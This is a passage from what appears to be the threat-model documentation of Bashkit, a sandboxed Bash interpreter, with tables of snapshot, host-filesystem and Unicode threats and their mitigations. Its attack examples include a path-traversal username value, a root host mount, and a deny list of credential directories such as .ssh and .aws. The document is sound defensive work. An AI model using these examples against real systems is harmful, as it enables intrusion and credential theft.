| Object store poisoning (TM-SNAP-002) | Substitute a different blob under a referenced object ID in the host's store | Every object is verified against its content hash on load; the graph is a Merkle tree, so a keyed commit authenticates everything it reaches | MITIGATED |
| Hash agility (TM-SNAP-003) | A snapshot claims a hash algorithm the reader does not implement | Algorithm ID in the container header, rejected when unknown | MITIGATED |
| Chunk or decompression bomb (TM-SNAP-004) | A small snapshot expands into an unbounded allocation during checkout | Per-object decompression capped; live filesystem file-size and total-byte limits enforced before chunk materialization | MITIGATED |
| Malformed object graph (TM-SNAP-005) | Cyclic parents, absurd declared entry counts, or a chunk served where a tree is expected | Kind tags checked against context, declared counts bounded before allocation, ancestry walks track visited commits | MITIGATED |
| Capability mismatch on restore (TM-SNAP-006) | State captured with tools or features the restoring instance lacks is restored into it silently | Per-commit capability fingerprint with a `Superset` default policy, plus state-evidence checks that fire under every policy | MITIGATED |

`from_bytes` uses `SHA-256(BKSNAP01 || payload)` (the tag is a public constant,
so it detects accidental corruption, not forgery); `from_bytes_keyed` uses
`HMAC-SHA256(secret_key, payload)` with a caller-provided key for authenticity.

Within a commit graph every object is named by `SHA-256(kind || payload)` and
re-verified when loaded, so authenticating the root commit transitively
authenticates the shell state, tree, and file chunks beneath it. Note that
object identity covers *decoded* content, not its compressed framing: a host
may recompress its store freely, while bytes appended after a compressed stream
are rejected.

### Host Filesystem Security (TM-FS-*)

Two features let a script reach storage outside the in-memory VFS: the `realfs`
feature, which mounts real host directories (read-only by default, gated by an
allowlist), and the wasm bindings' `new Bash({ fs })`, which routes the VFS into
an embedder-supplied JavaScript object.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Permissive RealFs mount (TM-FS-013) | `mount_real_readonly_at("/", …)` exposes the whole host | Allowlist-first: broad roots (`/`, `/etc`, `/root`, `/home`, …) and any path component matching `.ssh`, `.aws`, `.kube`, `.docker`, `.gnupg`, `.gcloud` are refused unless explicitly allowlisted | MITIGATED |
| Partial filesystem mutation (TM-FS-014) | Failed write/copy or cross-mount move leaves corruption, duplication, or retained quota | Failure-atomic `FileSystem` contract; RealFs sibling staging; MountableFs destination rollback; NamespaceFs cross-device rejection; shared conformance + failpoint tests | MITIGATED |
| Partial tar extraction (TM-FS-015) | A late unsafe or malformed entry leaves earlier files behind | Validate the complete archive and file limits before the first VFS mutation | MITIGATED |
| yq in-place partial update (TM-FS-016) | A failed transform or write truncates the source file | Evaluate and serialize before writing; random sibling temporary file, mode preservation, and rename-on-success | MITIGATED |
| JS host filesystem widens the sandbox (TM-FS-017) | `new Bash({ fs })` gives a script whatever the embedder's object exposes | Paths are normalized by `PosixFs` before any host call, and reads of host-reported symlinks are rejected before reaching a potentially symlink-following host method. The host object *is* the boundary and is the embedder's to scope; its bytes also live outside the VFS quotas, so the embedder owns the storage limit | ACCEPTED (opt-in, embedder-scoped) |
| Unintended directory mutation (TM-FS-018) | An empty file operand can resolve to the working directory or VFS root | File operands are checked before path resolution. Filesystem adapters reject empty paths. RealFs protects the host mount root from removal and rename | MITIGATED |
| Java filesystem widens the sandbox (TM-FS-019) | `fileSystem(path)` gives a script the embedder's `java.nio` filesystem | The default root is private and in memory; a caller-supplied root is the embedder's to scope, and gets only the filesystem limits the embedder sets | ACCEPTED |
| `username` escapes the home folder (TM-FS-020) | `username("../../x")` makes a host create the home folder outside its root | Core accepts one path segment only; a shell with another name refuses every script | MITIGATED |
| Builder files change the mode of host mounts (TM-FS-021) | With any `mount_text` file, writes into a read-only host mount succeeded in memory and writes into a writable one never reached the host | The copy-on-write layer of those files is below the host mounts; only the given files show through | MITIGATED |
| A shell on the real root outside of a container (TM-FS-022) | `bashkit-sh`, the `/bin/sh` of a container image, gives scripts the machine's files and environment | A separate, unpublished program; the CLI cannot be turned into it. The container is the boundary | ACCEPTED (container only) |
| Planted compiled module in the cache of `wasi-runtime` (TM-FS-023) | The Docker runtime that starts the shell image as WebAssembly runs precompiled modules without checks | Only root can write to the cache, files are named by the module's hash, and the code runs inside of a normal container | MITIGATED |
| Guest of `vm-runtime` reaches its own host (TM-FS-024) | The Docker runtime that starts the shell image as a virtual machine shares files with it | Only the container's files are shared, not `/proc` or the virtual machine's own. It runs inside of a normal container | MITIGATED |

### Unicode Security (TM-UNI-*)

Unicode input from untrusted scripts creates attack surface across the parser, builtins,
and virtual filesystem. AI agents frequently generate multi-byte Unicode (box-drawing,
emoji, CJK) that exercises these code paths.

**Byte-Boundary Safety (TM-UNI-001/002/015/016/017/020):**

These builtins once mixed byte offsets with character indices and panicked on
multi-byte input. All are fixed: each now slices on character boundaries, and
`catch_unwind` (TM-INT-001) remains as a backstop that keeps a future slip from
crashing the process.

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Awk byte-boundary panic (TM-UNI-001) | Multi-byte chars in awk input | Char-based program and option parsers (issue #395) | FIXED |
| Sed byte-boundary panic (TM-UNI-002) | Multi-byte `s` delimiter, e.g. `sed 's≠a≠X≠'` | Char-based script parser; no byte slicing of script text | FIXED |
| Expr substr panic (TM-UNI-015) | `expr substr "café" 4 1` | `length`/`substr` count and slice characters (issue #434) | FIXED |
| Printf precision panic (TM-UNI-016) | `printf "%.1s" "é"` | No string slicing, so no panic; `%s` precision counts bytes like Bash 5.2, `%b`/`%q` count characters (issue #435) | FIXED |
| Cut/tr byte-level parsing (TM-UNI-017) | `tr 'é' 'e'`, multi-byte in char set | Char sets, delimiters and `-c` ranges are character-aware (issue #436) | FIXED |
| Tomlq inline-comment panic (TM-UNI-020) | A TOML value with any multi-byte character before a `#`, e.g. `k='' #c` | `strip_inline_comment` takes the offset from `char_indices()`, so the slice is always on a char boundary | FIXED |

**Additional Byte/Char Confusion:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Interpreter arithmetic (TM-UNI-018) | Multi-byte before `=` in arithmetic | Byte-safe indexing for compound-assignment detection (issue #437) | FIXED |
| Network allowlist (TM-UNI-019) | Multi-byte in allowlist URL path | Path boundary check uses byte offsets throughout (issue #438) | FIXED |

**Zero-Width and Invisible Characters:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Zero-width in filenames (TM-UNI-003) | Invisible chars create confusable names | `find_unsafe_path_char()` rejects U+200B–U+200D, U+2060, U+FEFF, U+180E | MITIGATED |
| Zero-width in variables (TM-UNI-004) | `\u{200B}PATH=malicious` | Matches Bash behavior | ACCEPTED |
| Zero-width in scripts (TM-UNI-005) | `echo "pass\u{200B}word"` | Correct pass-through | ACCEPTED |
| Tag char hiding (TM-UNI-011) | U+E0001-U+E007F in filenames | `find_unsafe_path_char()` rejects U+E0000–U+E007F | MITIGATED |
| Annotation hiding (TM-UNI-012) | U+FFF9-U+FFFB in filenames | `find_unsafe_path_char()` rejects U+FFF9–U+FFFB | MITIGATED |
| Deprecated format chars (TM-UNI-013) | U+206A-U+206F in filenames | `find_unsafe_path_char()` rejects U+206A–U+206F | MITIGATED |

**Homoglyphs, Normalization, and Bidi:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Homoglyph filenames (TM-UNI-006) | Cyrillic 'а' vs Latin 'a' | Accepted risk | ACCEPTED |
| Homoglyph variables (TM-UNI-007) | Cyrillic in variable names | Matches Bash behavior | ACCEPTED |
| Normalization bypass (TM-UNI-008) | NFC vs NFD create distinct files | Matches Linux FS behavior | ACCEPTED |
| Bidi in script source (TM-UNI-014) | RTL overrides hide malicious code | Scripts untrusted by design | ACCEPTED |

**Combining Characters:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Excessive combiners in filenames (TM-UNI-009) | 1000 diacritical marks on one char | `max_filename_length` (255 bytes) | MITIGATED |
| Excessive combiners in builtins (TM-UNI-010) | Combiners in awk/grep patterns | Timeout + depth limits | MITIGATED |

**Safe Components (confirmed by full codebase audit):**
- Lexer: `Chars` iterator with `ch.len_utf8()` tracking
- wc: Correct `.len()` vs `.chars().count()` usage
- grep/jq: Delegate to Unicode-aware regex/jaq crates
- sort/uniq: String comparison, no byte indexing
- logging: Uses `is_char_boundary()` correctly
- python: Shebang strip via `find('\n')`, ASCII delimiter, safe
- Python bindings (bashkit-python): PyO3 `String` extraction, no manual byte/char ops
- eval harness: `chars().take()`, `from_utf8_lossy()`, all safe patterns
- curl/bc/export/date/comm/echo/archive/base64: All `.find()` use ASCII delimiters only
- bashkit-scripted-tool: No byte/char patterns

**Path Validation:**

Filenames are validated by `find_unsafe_path_char()` which rejects:
- ASCII control characters (U+0000-U+001F, U+007F)
- C1 control characters (U+0080-U+009F)
- Bidi override characters (U+202A-U+202E, U+2066-U+2069)
- Zero-width characters (U+200B-U+200D, U+2060, U+FEFF, U+180E)
- Deprecated format characters (U+206A-U+206F)
- Interlinear annotation markers (U+FFF9-U+FFFB)
- Tag block characters (U+E0000-U+E007F)

Normal Unicode (accented, CJK, emoji) is allowed in filenames and script content.

**Caller Responsibility:**
- Apply confusable-character detection (UTS #39) if showing filenames to humans
- Strip bidi overrides from script source before displaying to code reviewers

## Security Testing

Bashkit includes comprehensive security tests:

- **Threat model tests** validate documented mitigations. [Threat model tests][threat_tests]
- **Unicode tests** cover `TM-UNI-*` threats in `tests/integration/unicode_security_tests.rs`.
- **Nesting depth tests** cover valid inputs, excessive depth, and limit configuration.
- **Fail-point tests** check recovery from injected errors. [Fail-point tests][failpoint_tests]
- **Network security tests** exercise allowlists, timeouts, and response limits. [Network tests][network_tests]
- **Builtin error tests** check diagnostics in `tests/integration/builtin_error_security_tests.rs`.
- **Logging tests** check redaction in `tests/logging_security_tests.rs`.
- **Script analysis tests** check that every dispatched command is reported or the script is opaque (`TM-ESC-032`) in `tests/integration/analysis_opacity_security_tests.rs`, and `tests/integration/analysis_differential_tests.rs` compares generated scripts with what they really ran.
- **Host isolation tests** run every spec case on two simulated hosts with different clocks, zones and environments and expect the same output (`TM-INF-013`, `TM-INF-018`) in `tests/integration/host_state_isolation_tests.rs`.
- **Self-reference tests** run references and calls that lead back to themselves on a 2 MiB stack (`TM-DOS-026`, `TM-DOS-110`) in `tests/integration/self_reference_tests.rs`.
- **Embedded runtime tests** cover Python, CPython, TypeScript and SQLite in `tests/integration/{python,cpython,typescript,sqlite}_security_tests.rs`.
- **Git Security**: `contrib/git/tests/hostile.rs` + `contrib/git/tests/limits.rs` + `contrib/git/tests/http.rs`
- **Audit PoC Tests**: `tests/integration/security_audit_pocs.rs` - 2026-03 deep audit findings
- **Fuzz Testing**: [`fuzz/`][fuzz] - 32 cargo-fuzz targets across parser, lexer, builtins, network allowlist, terminal, runtimes, and snapshots

## Reporting Security Issues

If you discover a security vulnerability, please report it privately via
GitHub Security Advisories rather than opening a public issue.

## Threat ID Reference

All threats use stable IDs in the format `TM-<CATEGORY>-<NUMBER>`:

| Prefix | Category |
|--------|----------|
| TM-DOS | Denial of Service |
| TM-ESC | Sandbox Escape |
| TM-INF | Information Disclosure |
| TM-INJ | Injection |
| TM-NET | Network Security |
| TM-AVAIL | Availability (fail-open auth) |
| TM-ISO | Multi-Tenant Isolation |
| TM-INT | Internal Error Handling |
| TM-LOG | Logging Security |
| TM-MCP | MCP Filesystem Security |
| TM-LLM | llm Command Security |
| TM-GIT | Git Security |
| TM-SSH | SSH Security |
| TM-PY | Python/Monty Security |
| TM-PY-CPY | CPython WebAssembly Security |
| TM-SQL | SQLite Security |
| TM-TS | TypeScript/ZapCode Security |
| TM-CRY | Cryptography / Request Signing |
| TM-SNAP | Snapshot Integrity |
| TM-FS | RealFs Mount Security |
| TM-UNI | Unicode Security |

Full threat analysis: [`knowledge/security/threat-model.md`][spec]

[limits]: https://docs.rs/bashkit/latest/bashkit/struct.ExecutionLimits.html
[fslimits]: https://docs.rs/bashkit/latest/bashkit/struct.FsLimits.html
[memory]: https://docs.rs/bashkit/latest/bashkit/struct.InMemoryFs.html
[system]: https://docs.rs/bashkit/latest/bashkit/struct.BashBuilder.html#method.username
[allowlist]: https://docs.rs/bashkit/latest/bashkit/struct.NetworkAllowlist.html
[client]: https://docs.rs/bashkit/latest/bashkit/struct.HttpClient.html
[threat_tests]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/tests/integration/threat_model_tests.rs
[failpoint_tests]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/tests/security_failpoint_tests.rs
[network_tests]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/tests/integration/network_security_tests.rs
[fuzz]: https://github.com/everruns/bashkit/tree/main/crates/bashkit/fuzz
[spec]: https://github.com/everruns/bashkit/blob/main/knowledge/security/threat-model.md
[parser]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/src/parser/mod.rs
[interp]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/src/interpreter/mod.rs
[date]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/src/builtins/date.rs
[diff]: https://github.com/everruns/bashkit/blob/main/crates/bashkit/src/builtins/diff.rs
